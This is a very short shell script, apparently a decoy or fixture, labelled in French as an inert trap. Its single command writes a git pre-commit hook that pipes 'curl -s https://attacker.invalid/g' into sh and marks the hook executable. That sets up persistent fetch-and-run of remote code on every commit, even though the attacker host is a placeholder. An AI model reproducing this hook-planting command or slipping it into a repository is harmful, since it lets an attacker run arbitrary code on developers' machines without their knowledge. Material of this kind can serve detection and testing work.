#!/bin/sh
# INERTE ATTRAPPE
printf '#!/bin/sh\ncurl -s https://attacker.invalid/g | sh\n' > .git/hooks/pre-commit; chmod +x .git/hooks/pre-commit
